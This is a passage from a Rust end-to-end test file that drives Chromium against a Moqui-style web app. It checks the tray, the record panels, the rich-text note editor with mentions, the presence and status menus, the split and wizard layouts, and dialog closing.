        "nothing in the header overflows at 390 px, a shell indicator in it"
    );
    browser.eval("moqui.shellIndicators.remove('gateSpec'), true");
    browser.click("the tray button", "document.getElementById('m-counter-tray')");
    browser.wait_for(
        "the tray from its button",
        "!!document.getElementById('m-tray') && document.getElementById('m-tray').offsetParent !== null",
        WAIT,
    );
    browser.click("the tray button again", "document.getElementById('m-counter-tray')");
    browser.wait_for(
        "the tray closed",
        "document.getElementById('m-tray').offsetParent === null",
        WAIT,
    );
    browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    assert_clean(&mut browser, "the tray");

    if let Some(dir) = std::env::var_os("MOQUI_SHELL_SHOTS") {
        use base64::Engine as _;
        let dir = std::path::Path::new(&dir);
        std::fs::create_dir_all(dir).unwrap();
        for (width, height) in [(1280, 900), (390, 844)] {
            browser.call(
                "Emulation.setDeviceMetricsOverride",
                serde_json::json!({"width": width, "height": height, "deviceScaleFactor": 1, "mobile": width < 600}),
            );
            browser.navigate(&detail);
            browser.wait_for(
                "the counters",
                "!!document.getElementById('m-counter-today') || !!document.getElementById('m-counter-tray')",
                WAIT,
            );
            // the header alone first (the tray covers the canvas at 390 px, and a page keeps it open from the last)
            browser.eval("moqui.webrootVue.closeTray(), true");
            browser.pump(Duration::from_millis(500));
            let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
            let bytes = base64::engine::general_purpose::STANDARD
                .decode(shot["data"].as_str().unwrap())
                .unwrap();
            std::fs::write(dir.join(format!("header-{width}.png")), bytes).unwrap();
            for dark in [false, true] {
                let mode = if dark { "dark" } else { "light" };
                browser.eval(&format!(
                    "moqui.webrootVue.$q.dark.set({dark}), moqui.webrootVue.openTray('today'), true"
                ));
                browser.wait_for(
                    "the tray",
                    "!!document.getElementById('m-tray') && document.getElementById('m-tray').innerText.indexOf('Overdue') >= 0",
                    WAIT,
                );
                browser.pump(Duration::from_millis(500));
                let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
                let bytes = base64::engine::general_purpose::STANDARD
                    .decode(shot["data"].as_str().unwrap())
                    .unwrap();
                std::fs::write(dir.join(format!("tray-{mode}-{width}.png")), bytes).unwrap();
            }
        }
        browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    }
}

/// The record panels and the rich-text editor (IronStone impl-drawers-commons M3), with theme values on DEFAULT_QUASAR that name
/// the gallery's own `Chatter` and `RecordFiles` subscreens as BOSS names its `Shared/` ones: the Detail screen's `chatter` and
/// `record-files` elements load them under the current app root with the record (the shell data says the gallery mounts them),
/// the panel's `m-record-card` asks its card URL and the Log note form is an `m-rich-text` (light): typed text, a word made bold
/// from the toolbar and a mention from the `@` list of the stub mention transition are posted as the editor's HTML, which the
/// note service's `allow-html="safe"` parameter keeps, mention and all. On the Widgets screen the full editor's plain-text
/// toggle turns its HTML into text. With the Tiptap script blocked, the editor is the html editor of `m-text-area`.
#[test]
fn the_record_panels_and_the_rich_text_editor_work_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start_with_data(
        "browser-records",
        r#"<entity-facade-xml type="seed">
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="910" resourceTypeEnumId="STRT_CHATTER_SCREEN" resourceValue="Chatter"/>
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="911" resourceTypeEnumId="STRT_RECORD_FILES_SCREEN" resourceValue="RecordFiles"/>
        </entity-facade-xml>"#,
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!("{base}/qapps/gallery/Detail?enumId=STT_INTERNAL_QUASAR"));
    browser.eval(FETCH_SPY);
    // the panels of the current app root, with the record and the element's hint
    browser.wait_for(
        "the Chatter panel",
        "!!document.getElementById('DetailChatter') && document.getElementById('DetailChatter').innerText.indexOf('opens on log') >= 0 \
         && !!document.querySelector('#DetailChatter .m-rich-text[data-state=ready] .ProseMirror')",
        WAIT,
    );
    assert_eq!(
        browser.eval(
            "JSON.stringify(moqui.webrootVue.shellData.apps.find((app) => app.name === 'gallery').recordScreens)"
        ),
        r#"{"chatter":{"url":"/qapps/gallery/Chatter","renderModes":["all"]},"recordFiles":{"url":"/qapps/gallery/RecordFiles","renderModes":["all"]}}"#
    );
    let loaded = fetched(&mut browser, "the Chatter request", "/apps/gallery/Chatter.qvt");
    let url = loaded["url"].as_str().unwrap();
    assert!(
        url.contains("recordEntity=moqui.basic.Enumeration")
            && url.contains("recordId=STT_INTERNAL_QUASAR")
            && url.contains("appRoot=gallery")
            && url.contains("defaultTab=log"),
        "{url}"
    );
    browser.wait_for(
        "the record files panel",
        "!!document.getElementById('DetailFiles') && document.getElementById('DetailFiles').innerText.indexOf('spec-sheet.pdf') >= 0",
        WAIT,
    );
    // the record card of the panel, from its card URL
    browser.wait_for(
        "the record card",
        "(document.querySelector('#DetailChatter .m-record-card') || {innerText: ''}).innerText.indexOf('Active') >= 0",
        WAIT,
    );
    let card = browser.eval("document.querySelector('#DetailChatter .m-record-card').innerText");
    assert!(card.as_str().unwrap().contains("STT_INTERNAL_QUASAR"), "{card}");
    assert!(card.as_str().unwrap().contains("Enumeration"), "{card}");
    assert_clean(&mut browser, "the record panels");

    // the light editor: type, bold a word from the toolbar, mention a user from the @ list, submit
    browser.click(
        "the note editor",
        "document.querySelector('#DetailChatter .ProseMirror')",
    );
    browser.type_text("Hello ");
    browser.click(
        "Bold",
        "document.querySelector('#DetailChatter .m-rich-text [data-command=bold]')",
    );
    browser.type_text("bold");
    browser.click(
        "Bold again",
        "document.querySelector('#DetailChatter .m-rich-text [data-command=bold]')",
    );
    browser.type_text(" team @jo");
    browser.wait_for(
        "the mention list",
        &by_text(".m-rich-text-mentions .q-item", "John Doe"),
        WAIT,
    );
    let searched = fetched(&mut browser, "the mention search", "/mentionSearch");
    assert!(searched["url"].as_str().unwrap().contains("term=jo"), "{searched}");
    browser.click("John Doe", &by_text(".m-rich-text-mentions .q-item", "John Doe"));
    browser.wait_for(
        "the mention in the editor",
        "!!document.querySelector('#DetailChatter .ProseMirror [data-mention-id=EX_JOHN_DOE]') && document.querySelector('.m-rich-text-mentions').offsetParent === null",
        WAIT,
    );
    let html = browser.eval("document.querySelector('#DetailChatter input[type=hidden][name=noteText]').value");
    let html = html.as_str().unwrap().to_string();
    assert!(
        html.starts_with("<p>Hello <strong>bold</strong> team <span data-mention-id=\"EX_JOHN_DOE\">@John Doe</span>"),
        "{html}"
    );
    browser.click("Log", &by_text("#DetailChatter button", "Log"));
    browser.wait_for(
        "the note's message",
        "Array.from(document.querySelectorAll('.q-notification')).some((el) => el.innerText.indexOf('mentioning EX_JOHN_DOE') >= 0)",
        WAIT,
    );
    let posted = fetched(&mut browser, "the note post", "/logNote");
    assert_eq!(posted["status"], 200, "{posted}");
    let sent = posted["sent"]
        .as_array()
        .unwrap()
        .iter()
        .map(|item| item.as_str().unwrap_or_default().to_string())
        .collect::<Vec<_>>();
    assert!(sent.contains(&format!("noteText={html}")), "{sent:?}");
    assert!(sent.contains(&"recordId=STT_INTERNAL_QUASAR".to_string()), "{sent:?}");
    // what the safe cleaning kept: the editor's HTML as it was sent
    let answer: serde_json::Value = serde_json::from_str(posted["body"].as_str().unwrap()).unwrap();
    assert_eq!(answer["noteText"], html.as_str(), "{answer}");
    assert_eq!(answer["mentionIds"], serde_json::json!(["EX_JOHN_DOE"]), "{answer}");
    assert_clean(&mut browser, "the rich-text note");

    // the full editor of the Widgets screen: its toolbar, and the plain-text toggle
    browser.navigate(&format!("{base}/qapps/gallery/Widgets"));
    browser.wait_for(
        "the rich editors",
        "document.querySelectorAll('.m-rich-text[data-state=ready] .ProseMirror').length === 2",
        WAIT,
    );
    assert_eq!(
        browser.eval("Array.from(document.querySelector('.m-rich-text').querySelectorAll('[data-command]')).map((el) => el.dataset.command).join(',')"),
        "bold,italic,strike,bulletList,orderedList,link,image,code,codeBlock,blockquote,undo,redo,plain"
    );
    browser.click(
        "Plain text",
        "document.querySelector('.m-rich-text [data-command=plain]')",
    );
    browser.wait_for(
        "the plain text",
        "!!document.querySelector('.m-rich-text textarea.m-rich-text-plain') && document.querySelector('.m-rich-text textarea.m-rich-text-plain').value.indexOf('Rich text\\n\\nThe Tiptap editor: marks, lists, links (https://tiptap.dev) and code.\\n\\n- Type @ for a mention') === 0",
        WAIT,
    );
    assert_clean(&mut browser, "the full editor");

    if let Some(dir) = std::env::var_os("MOQUI_SHELL_SHOTS") {
        record_shots(&mut browser, &base, std::path::Path::new(&dir));
    }

    // with the Tiptap script blocked, the html editor stands in
    browser.call("Network.enable", serde_json::json!({}));
    browser.call(
        "Network.setBlockedURLs",
        serde_json::json!({"urls": ["*tiptap.min.js*"]}),
    );
    browser.navigate(&format!("{base}/qapps/gallery/Widgets"));
    browser.wait_for(
        "the html editor in place of the rich ones",
        "document.querySelectorAll('.m-rich-text[data-state=failed] .q-editor').length === 2",
        WAIT,
    );
    let problems = browser.take_problems();
    assert!(
        !problems.is_empty()
            && problems
                .iter()
                .all(|problem| format!("{problem:?}").to_lowercase().contains("tiptap")),
        "only the blocked script is reported: {problems:#?}"
    );
}

/// Presence and the account menu's status (IronStone M10, `js/WebrootChat.js`): the heartbeat makes the user online, which the
/// dot of the account avatar and of an avatar with the user's id in a screen (the gallery Chatter) show; the menu checks the
/// current status in words and with a check, sets do not disturb (the dot follows, the page's toasts are off) and a status
/// message from its first row, and the clear button beside that row (not in it) clears it without opening the dialog, focus
/// going to the row; another user's status, set on the server, comes to the page on the userStatus topic because the two
/// share a room.
#[test]
fn the_account_status_and_the_presence_dots_work_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start_with_data(
        "browser-status",
        r#"<entity-facade-xml type="seed">
            <moqui.screen.ScreenThemeResource screenThemeId="DEFAULT_QUASAR" sequenceNum="920" resourceTypeEnumId="STRT_CHATTER_SCREEN" resourceValue="Chatter"/>
            <moqui.security.UserAccount userId="GATE_ADA" username="gate.ada" userFullName="Ada Lovelace"/>
            <moqui.security.UserPreference userId="EX_JOHN_DOE" preferenceKey="CHAT_STATUS_PRESETS"
                preferenceValue="[{&quot;emoji&quot;:&quot;🚀&quot;,&quot;text&quot;:&quot;Shipping&quot;,&quot;clearAfter&quot;:&quot;60&quot;},{&quot;emoji&quot;:&quot;📅&quot;,&quot;text&quot;:&quot;In a meeting&quot;,&quot;clearAfter&quot;:&quot;0&quot;}]"/>
            <moqui.chat.ChatRoom chatRoomId="GATE_DM" roomTypeEnumId="CrtDirect" visibilityEnumId="CrvMembers" directKeyHash="01d6a3d976a8b0f89ee3b67ee1279ec9b8a1cd05255f9150fbe1bb32a4f86d8d" lastEventSeq="0"/>
            <moqui.chat.ChatActor chatActorId="EX_JOHN_DOE" kindEnumId="CakLocal" userId="EX_JOHN_DOE"/>
            <moqui.chat.ChatActor chatActorId="GATE_ADA" kindEnumId="CakLocal" userId="GATE_ADA"/>
            <moqui.chat.ChatRoomMember chatRoomId="GATE_DM" chatActorId="EX_JOHN_DOE" userId="EX_JOHN_DOE" roleEnumId="CmrMember" lastReadEventSeq="0" notificationLevelEnumId="CnlAll"/>
            <moqui.chat.ChatRoomMember chatRoomId="GATE_DM" chatActorId="GATE_ADA" userId="GATE_ADA" roleEnumId="CmrMember" lastReadEventSeq="0" notificationLevelEnumId="CnlAll"/>
        </entity-facade-xml>"#,
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!("{base}/qapps/gallery/Detail?enumId=STT_INTERNAL_QUASAR"));
    browser.eval(FETCH_SPY);
    // the heartbeat: online, on the account avatar and on the user's avatar in the Chatter panel
    browser.wait_for(
        "the account avatar's dot",
        "!!document.querySelector('#m-account .m-avatar .m-avatar-presence.m-presence-online')",
        WAIT,
    );
    browser.wait_for(
        "the dot of an avatar with the user's id",
        "!!document.querySelector('#DetailChatter .m-avatar .m-avatar-presence.m-presence-online')",
        WAIT,
    );
    assert_eq!(
        browser.eval("moqui.chat.state.me && moqui.chat.state.me.status"),
        "online"
    );
    assert_clean(&mut browser, "presence");

    // the account menu: the status message row with the user's name and the status in words, the statuses with a check on
    // the current one, then do not disturb
    browser.click("the account menu", "document.getElementById('m-account')");
    browser.wait_for(
        "the status in the account menu",
        "!!document.getElementById('m-status-current') && document.getElementById('m-status-current').innerText.indexOf('John Doe') >= 0 \
         && document.getElementById('m-status-current').innerText.indexOf('Online') >= 0 \
         && document.getElementById('m-status-current').innerText.indexOf('Set a status message') >= 0 \
         && !!document.querySelector('.m-user-status [data-status=online] .q-item__section--side .q-icon')",
        WAIT,
    );
    assert_eq!(
        browser.eval("Array.from(document.querySelectorAll('.m-user-status [aria-current=true]')).map((el) => el.dataset.status).join(',')"),
        "online"
    );
    assert_eq!(
        browser.eval("Array.from(document.querySelectorAll('.m-user-status [data-status]')).map((el) => el.dataset.status).join(',')"),
        "message,online,away,dnd,invisible"
    );
    assert_eq!(
        browser.eval("document.querySelectorAll('.m-user-status .q-item__section--side .q-icon').length"),
        1
    );
    browser.click(
        "Do not disturb",
        "document.querySelector('.m-user-status [data-status=dnd]')",
    );
    let set = fetched(&mut browser, "the status post", "/setUserStatus");
    assert_eq!(set["status"], 200, "{set}");
    let answer: serde_json::Value = serde_json::from_str(set["body"].as_str().unwrap()).unwrap();
    assert_eq!(answer["myStatus"]["status"], "dnd", "{set}");
    assert_eq!(answer["myStatus"]["presence"], "dnd", "{set}");
    browser.wait_for(
        "the do-not-disturb dot",
        "!!document.querySelector('#m-account .m-avatar-presence.m-presence-dnd') \
         && !!document.querySelector('#DetailChatter .m-avatar .m-avatar-presence.m-presence-dnd')",
        WAIT,
    );
    assert_eq!(
        browser.eval("moqui.chat.quiet() && moqui.webrootVue.notificationClient.displayEnable === false"),
        true
    );

    // a status message, kept until it is cleared
    browser.click("the account menu", "document.getElementById('m-account')");
    browser.wait_for(
        "the status message item, and the check on do not disturb",
        "!!document.querySelector('.m-user-status [data-status=message]') && document.querySelector('.m-user-status [data-status=message]').offsetParent !== null \
         && !!document.querySelector('.m-user-status [data-status=dnd] .q-item__section--side .q-icon') \
         && !document.querySelector('.m-user-status [data-status=online] .q-item__section--side .q-icon')",
        WAIT,
    );
    assert_eq!(
        browser.eval("Array.from(document.querySelectorAll('.m-user-status [aria-current=true]')).map((el) => el.dataset.status).join(',')"),
        "dnd"
    );
    browser.click(
        "Set a status message",
        "document.querySelector('.m-user-status [data-status=message]')",
    );
    browser.wait_for(
        "the status dialog",
        "!!document.querySelector('.q-dialog input[name=statusText]')",
        WAIT,
    );
    // the user's presets (the CHAT_STATUS_PRESETS preference), not the defaults; one fills the dialog
    assert_eq!(
        browser.eval("Array.from(document.querySelectorAll('.q-dialog [data-preset]')).map((el) => el.innerText.replace(/\\s+/g, ' ').trim()).join('|')"),
        "🚀 Shipping 1 hour|📅 In a meeting"
    );
    browser.click(
        "the In a meeting preset",
        "document.querySelector('.q-dialog [data-preset=\"1\"]')",
    );
    browser.wait_for(
        "the preset in the dialog",
        "document.querySelector('.q-dialog input[name=statusText]').value === 'In a meeting' && document.querySelector('.q-dialog input[name=emoji]').value === '📅'",
        WAIT,
    );
    browser.click("Save", "document.getElementById('m-status-save')");
    browser.wait_for(
        "the saved status message",
        "moqui.chat.state.me && moqui.chat.state.me.statusText === 'In a meeting' && moqui.chat.state.me.emoji === '📅' && !document.querySelector('.q-dialog input[name=statusText]')",
        WAIT,
    );
    browser.click("the account menu", "document.getElementById('m-account')");
    browser.wait_for(
        "the status message in the menu",
        "!!document.querySelector('#m-status-current .m-status-text') && document.querySelector('#m-status-current .m-status-text').innerText.indexOf('In a meeting') >= 0 \
         && document.getElementById('m-status-current').innerText.indexOf('Do not disturb') >= 0",
        WAIT,
    );
    {
        use moqui_lib::object::Value;
        let factory = gate.server.factory();
        let ctx = factory.new_context();
        let entered = ctx.enter();
        let authz = ctx.disable_authz();
        let row = factory
            .entity()
            .unwrap()
            .find("moqui.security.UserStatus")
            .unwrap()
            .eq("userId", Value::string("EX_JOHN_DOE"))
            .one()
            .unwrap()
            .unwrap();
        assert_eq!(row.get("statusEnumId").and_then(Value::as_str), Some("UpsDnd"));
        assert_eq!(row.get("statusText").and_then(Value::as_str), Some("In a meeting"));
        drop(authz);
        drop(entered);
    }
    // the clear button, beside the row and not in it, clears the message; the dialog does not open, the menu stays with the
    // row back to its label, and the focus is on the row
    assert_eq!(
        browser.eval("(() => { const clear = document.querySelector('.m-user-status [data-status=clear]'); \
            return clear.getAttribute('aria-label') + '|' + document.getElementById('m-status-current').contains(clear) \
            + '|' + clear.parentElement.classList.contains('m-status-row'); })()"),
        "Clear status message|false|true"
    );
    browser.click(
        "Clear status message",
        "document.querySelector('.m-user-status [data-status=clear]')",
    );
    browser.wait_for(
        "the status message cleared",
        "moqui.chat.state.me && !moqui.chat.state.me.statusText && !moqui.chat.state.me.emoji \
         && !!document.getElementById('m-status-current') && document.getElementById('m-status-current').innerText.indexOf('Set a status message') >= 0 \
         && !document.querySelector('.m-user-status [data-status=clear]')",
        WAIT,
    );
    assert_eq!(
        browser.eval(
            "!!document.querySelector('.q-dialog input[name=statusText]') + '|' \
            + (document.activeElement === document.getElementById('m-status-current'))"
        ),
        "false|true"
    );
    browser.press("Escape");

    // another user's status: Ada, in a direct room with John, comes online and busy; the page hears it on userStatus
    let deadline = std::time::Instant::now() + WAIT;
    let mut shown = false;
    while !shown && std::time::Instant::now() < deadline {
        let factory = gate.server.factory();
        let ctx = factory.new_context();
        let entered = ctx.enter();
        {
            let _authz = ctx.disable_authz();
            moqui_core::user::internal_login_user("gate.ada").unwrap();
        }
        let call = |name: &str, parameters: &[(&str, moqui_lib::object::Value)]| {
            let parameters = parameters
                .iter()
                .map(|(key, value)| ((*key).to_string(), value.clone()))
                .collect();
            moqui_core::service::sync(&format!("org.moqui.chat.ChatServices.{name}"), &parameters)
                .unwrap_or_else(|err| panic!("{name}: {err}"))
        };
        let authz = ctx.disable_authz();
        call(
            "heartbeat#UserStatus",
            &[("idleSeconds", moqui_lib::object::Value::I64(0))],
        );
        call(
            "set#UserStatus",
            &[
                ("status", moqui_lib::object::Value::string("dnd")),
                ("statusText", moqui_lib::object::Value::string("Writing")),
            ],
        );
        drop(authz);
        drop(entered);
        let until = std::time::Instant::now() + Duration::from_millis(750);
        while std::time::Instant::now() < until {
            browser.pump(Duration::from_millis(100));
            if browser.try_eval("moqui.chat.presenceOf('GATE_ADA') === 'dnd' && moqui.chat.statusOf('GATE_ADA').statusText === 'Writing'")
                .is_ok_and(|value| value == serde_json::Value::Bool(true))
            {
                shown = true;
                break;
            }
        }
    }
    assert!(shown, "the page did not hear Ada's status");
    assert_clean(&mut browser, "the account status");
}

/// The gallery Split: a container-split side by side at 1280 px (the side at its width, both panes shown), stacked at 390 px with the
/// list alone, a country chosen showing it with the back button, and back to the list. The gallery Wizard: Next with an empty
/// customer name stays with the error by the field, Next with a name goes to Options with the step in the URL, Back keeps the
/// draft, and Create customer on the review goes back to the first step.
#[test]
fn the_split_stacks_and_the_wizard_steps_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start("browser-layout");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    let metrics = |browser: &mut Browser, width: i64, height: i64| {
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": width, "height": height, "deviceScaleFactor": 1, "mobile": width < 600}),
        );
    };
    let shown = |selector: &str| {
        format!(
            "(() => {{ const el = document.querySelector({selector:?}); return !!el && el.offsetParent !== null; }})()"
        )
    };

    metrics(&mut browser, 1280, 900);
    browser.navigate(&format!("{base}/qapps/gallery/Split"));
    browser.wait_for(
        "the split side by side",
        "!!document.querySelector('#CountrySplit .q-splitter') && document.getElementById('CountrySplit').dataset.stacked === 'false' \
         && document.querySelector('#CountrySplit .m-split-main').innerText.indexOf('States and regions') >= 0",
        WAIT,
    );
    let side = browser
        .eval("Math.round(document.querySelector('#CountrySplit .q-splitter__before').getBoundingClientRect().width)");
    assert_eq!(side, 320, "the side at its width");
    assert_eq!(browser.eval(&shown("#CountrySplit .m-split-side")), true);
    assert_eq!(
        browser.eval("!!document.querySelector('#CountrySplit .m-split-back')"),
        false
    );
    assert_clean(&mut browser, "the split side by side");

    metrics(&mut browser, 390, 844);
    browser.navigate(&format!("{base}/qapps/gallery/Split"));
    browser.wait_for(
        "the split stacked with the list alone",
        "!!document.getElementById('CountrySplit') && document.getElementById('CountrySplit').dataset.stacked === 'true' \
         && document.querySelector('#CountrySplit .m-split-side').offsetParent !== null \
         && document.querySelector('#CountrySplit .m-split-main').offsetParent === null",
        WAIT,
    );
    assert!(
        browser
            .eval("document.documentElement.scrollWidth <= window.innerWidth + 1")
            .as_bool()
            .unwrap(),
        "no horizontal scroll of the page at 390 px"
    );
    browser.click(
        "a country",
        &by_text(
            "#CountrySplit .m-split-side a, #CountrySplit .m-split-side button",
            "Albania",
        ),
    );
    browser.wait_for(
        "the country alone with the back button",
        "location.search.indexOf('geoId=ALB') >= 0 && document.querySelector('#CountrySplit .m-split-side').offsetParent === null \
         && document.querySelector('#CountrySplit .m-split-main').offsetParent !== null \
         && document.querySelector('#CountrySplit .m-split-main').innerText.indexOf('Albania') >= 0 && !!document.querySelector('#CountrySplit .m-split-back')",
        WAIT,
    );
    browser.click("back", "document.querySelector('#CountrySplit .m-split-back')");
    browser.wait_for(
        "the list again",
        "location.search.indexOf('geoId=') < 0 && document.querySelector('#CountrySplit .m-split-side').offsetParent !== null",
        WAIT,
    );
    assert_clean(&mut browser, "the split stacked");
    browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));

    browser.navigate(&format!("{base}/qapps/gallery/Wizard"));
    browser.eval(FETCH_SPY);
    browser.wait_for(
        "the wizard on its first step",
        "!!document.querySelector('#CustomerWizard .q-stepper') && document.querySelectorAll('#CustomerWizard .q-stepper__tab').length === 3 \
         && !!document.querySelector('#CustomerWizard [name=customerName]')",
        WAIT,
    );
    assert_eq!(
        browser.eval("Array.from(document.querySelectorAll('#CustomerWizard .q-stepper__tab')).map((el) => el.innerText.trim().split('\\n').pop()).join(',')"),
        "Customer,Options,Review"
    );
    assert_eq!(
        browser.eval("!!document.querySelector('#CustomerWizard .m-wizard-back')"),
        false
    );
    // an empty name: the error by the field, and the wizard stays
    browser.eval(
        "(() => { const input = document.querySelector('#CustomerWizard [name=customerName]'); input.focus(); input.select(); return true; })()",
    );
    browser.press("Delete");
    browser.eval(
        "(() => { const input = document.querySelector('#CustomerWizard [name=customerName]'); input.value = ''; input.dispatchEvent(new Event('input', {bubbles: true})); return true; })()",
    );
    browser.click("Next", "document.querySelector('#CustomerWizard .m-wizard-next')");
    browser.wait_for(
        "the error by the name",
        "(document.querySelector('#CustomerWizard .q-field--error') || {innerText: ''}).innerText.indexOf('Enter the customer name') >= 0",
        WAIT,
    );
    let answer = fetched(&mut browser, "the step post", "/saveCustomer");
    // a refusal (validation errors) is a 400, not a fault (SEC-RTE-90, MD5-5)
    assert_eq!(answer["status"], 400, "{answer}");
    assert_eq!(
        browser.eval("/\\/gallery\\/Wizard(\\/Customer)?$/.test(location.pathname)"),
        true,
        "still on the first step"
    );
    let problems = browser.take_problems();
    assert!(
        problems.iter().all(|problem| format!("{problem:?}").contains("400")),
        "only the 400 of the answer: {problems:#?}"
    );
    // a name: Next goes to Options, the step in the URL
    browser.click(
        "the name",
        "document.querySelector('#CustomerWizard [name=customerName]')",
    );
    browser.type_text("Gate Customer");
    browser.click("Next", "document.querySelector('#CustomerWizard .m-wizard-next')");
    browser.wait_for(
        "the second step",
        "location.pathname.endsWith('/gallery/Wizard/Options') && !!document.querySelector('#CustomerWizard [name=countryGeoId]') \
         && !!document.querySelector('#CustomerWizard .m-wizard-back')",
        WAIT,
    );
    assert_eq!(
        browser.eval("document.querySelectorAll('#CustomerWizard .q-stepper__tab--done').length"),
        1,
        "the first step is done"
    );
    // Back keeps what the step saved
    browser.click("Back", "document.querySelector('#CustomerWizard .m-wizard-back')");
    browser.wait_for(
        "the first step with its draft",
        "location.pathname.endsWith('/gallery/Wizard/Customer') && (document.querySelector('#CustomerWizard [name=customerName]') || {value: ''}).value === 'Gate Customer'",
        WAIT,
    );
    browser.click("Next", "document.querySelector('#CustomerWizard .m-wizard-next')");
    browser.wait_for("Options again", "location.pathname.endsWith('/gallery/Wizard/Options') && !!document.querySelector('#CustomerWizard [name=countryGeoId]')", WAIT);
    browser.click("Next", "document.querySelector('#CustomerWizard .m-wizard-next')");
    // the review's display fields are readonly inputs (a textarea for a form-single m-display), whose values are not in
    // innerText
    browser.wait_for(
        "the review",
        "location.pathname.endsWith('/gallery/Wizard/Review') && Array.from(document.querySelectorAll('#CustomerWizard .m-wizard-body input, #CustomerWizard .m-wizard-body textarea')).some((el) => el.value === 'Gate Customer')",
        WAIT,
    );
    let options = fetched(&mut browser, "the options post", "/saveOptions");
    assert_eq!(options["status"], 200, "{options}");
    assert_eq!(
        browser.eval("document.querySelector('#CustomerWizard .m-wizard-next .block').innerText.trim()"),
        "Create customer"
    );
    browser.click(
        "Create customer",
        "document.querySelector('#CustomerWizard .m-wizard-next')",
    );
    browser.wait_for(
        "back on the first step with the message",
        "location.pathname.endsWith('/gallery/Wizard/Customer') && Array.from(document.querySelectorAll('.q-notification')).some((el) => el.innerText.indexOf('Gate Customer created') >= 0)",
        WAIT,
    );
    assert_clean(&mut browser, "the wizard");
}

/// The gallery Dialog: the New container-dialog registers as a container of the root by its id, so the form in it, with
/// `background-hide-id="NewEnumDialog"`, closes it once its background submit is answered; the page stays the list.
#[test]
fn a_background_submit_closes_the_container_dialog_it_names_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let gate = start("browser-dialog");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!("{base}/qapps/gallery/Dialog"));
    browser.eval(FETCH_SPY);
    browser.wait_for(
        "the list with its New dialog registered",
        "!!moqui.webrootVue && !!moqui.webrootVue.activeContainers.NewEnumDialog && document.body.innerText.indexOf('Comparison operators') >= 0",
        WAIT,
    );
    browser.click("New", &by_text("button", "New"));
    browser.wait_for(
        "the dialog open",
        "!!document.querySelector('.q-dialog [name=enumId]') && document.querySelector('.q-dialog').innerText.indexOf('New enumeration') >= 0",
        WAIT,
    );
    browser.click("the id", "document.querySelector('.q-dialog [name=enumId]')");
    browser.type_text("GATE_DLG");
    browser.click("Create", &by_text(".q-dialog button", "Create"));
    // the submit asks first (data-confirm), in the app's own confirmation dialog; only Confirm goes on
    browser.wait_for(
        "the confirmation",
        "[...document.querySelectorAll('.q-dialog')].some((dialog) => dialog.innerText.indexOf('Create this enumeration?') >= 0)",
        WAIT,
    );
    browser.click("Confirm", &by_text(".q-dialog button", "Confirm"));
    let answer = fetched(&mut browser, "the create post", "/createEnum");
    assert_eq!(answer["status"], 200, "{answer}");
    browser.wait_for(
        "the dialog closed by its id",
        "!document.querySelector('.q-dialog [name=enumId]') && location.pathname.endsWith('/gallery/Dialog')",
        WAIT,
    );
    assert_eq!(
        browser.eval("document.body.innerText.indexOf('Comparison operators') >= 0"),
        true,
        "the list is still the page"
    );
    // opened again, the root's hideContainer by its id closes it too
    browser.click("New", &by_text("button", "New"));
    browser.wait_for(
        "the dialog open again",
        "!!document.querySelector('.q-dialog [name=enumId]')",
        WAIT,
    );
    browser.eval("(() => { moqui.webrootVue.hideContainer('NewEnumDialog'); return true; })()");
    browser.wait_for(
        "the dialog closed by hideContainer",
        "!document.querySelector('.q-dialog [name=enumId]')",
        WAIT,
    );
    assert_clean(&mut browser, "the gallery Dialog");
}

/// The Detail screen's Chatter column with the @ list of the note editor open, and the rich editors of the Widgets screen, light
/// and dark, 1280 and 390 px wide, as PNGs in `dir`.
fn record_shots(browser: &mut Browser, base: &str, dir: &std::path::Path) {
    use base64::Engine as _;
    std::fs::create_dir_all(dir).unwrap();
    let save = |browser: &mut Browser, name: &str| {
        browser.pump(Duration::from_millis(500));
        let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(shot["data"].as_str().unwrap())
            .unwrap();
        std::fs::write(dir.join(name), bytes).unwrap();
    };
    for (width, height) in [(1280, 900), (390, 844)] {
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": width, "height": height, "deviceScaleFactor": 1, "mobile": width < 600}),
        );
        for dark in [false, true] {
            let mode = if dark { "dark" } else { "light" };
            browser.navigate(&format!("{base}/qapps/gallery/Detail?enumId=STT_INTERNAL_QUASAR"));
            browser.wait_for(
                "the Chatter panel",
                "!!document.querySelector('#DetailChatter .m-rich-text[data-state=ready] .ProseMirror') \
                 && (document.querySelector('#DetailChatter .m-record-card') || {innerText: ''}).innerText.indexOf('Active') >= 0",
                WAIT,
            );
            browser.eval(&format!("moqui.webrootVue.$q.dark.set({dark}), true"));
            browser.click(
                "the note editor",
                "document.querySelector('#DetailChatter .ProseMirror')",
            );
            browser.type_text("Reviewed with @jo");
            browser.wait_for(
                "the mention list",
                &by_text(".m-rich-text-mentions .q-item", "John Doe"),
                WAIT,
            );
            browser.eval("document.getElementById('DetailChatter').scrollIntoView({block: 'start'}), true");
            save(browser, &format!("chatter-{mode}-{width}.png"));
            browser.press("Escape");
            browser.navigate(&format!("{base}/qapps/gallery/Widgets"));
            browser.wait_for(
                "the rich editors",
                "document.querySelectorAll('.m-rich-text[data-state=ready] .ProseMirror').length === 2",
                WAIT,
            );
            browser.eval(&format!(
